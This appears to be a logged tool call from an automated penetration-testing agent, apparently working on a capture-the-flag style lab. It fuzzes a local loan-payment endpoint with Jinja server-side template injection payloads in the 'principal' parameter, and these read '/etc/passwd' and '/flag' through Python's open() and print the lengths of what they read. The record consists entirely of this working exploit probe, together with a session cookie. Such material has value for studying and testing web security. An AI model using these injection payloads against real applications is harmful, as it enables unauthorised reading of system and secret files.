# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":4,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%print(open('/etc/passwd')|attr('read')()|length)%}","{%print(open('/flag')|attr('read')()|length)%}","{%print(open('/etc/passwd')|attr('read')()|list|length)%}","{%print(open('/etc/passwd')|attr('read')()|string|length)%}"]}},"identifier":"ssti_etc_passwd_vs_flag"}
```

